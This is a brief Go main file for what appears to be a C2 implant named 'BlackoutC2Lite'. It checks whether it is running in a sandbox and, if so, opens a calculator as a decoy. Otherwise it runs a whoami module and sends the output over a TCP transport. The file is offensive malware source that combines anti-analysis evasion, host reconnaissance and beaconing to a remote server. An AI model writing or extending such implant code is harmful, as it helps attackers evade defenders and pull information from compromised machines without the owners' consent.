package main

import (
	"BlackoutC2Lite/Modules/Execution/Whoami"
	"BlackoutC2Lite/Modules/Stealth/AntiSandbox"
	"BlackoutC2Lite/Core/Transports/tcp"
	"fmt"
)

func main() {
	if AntiSandbox.Checksandbox() {
		// yes its little evil .
		fmt.Println("oh...")
		AntiSandbox.Calulator()
	} else {
		Whoami.Whoami()
		tcp.TcpSend()
	
	}
}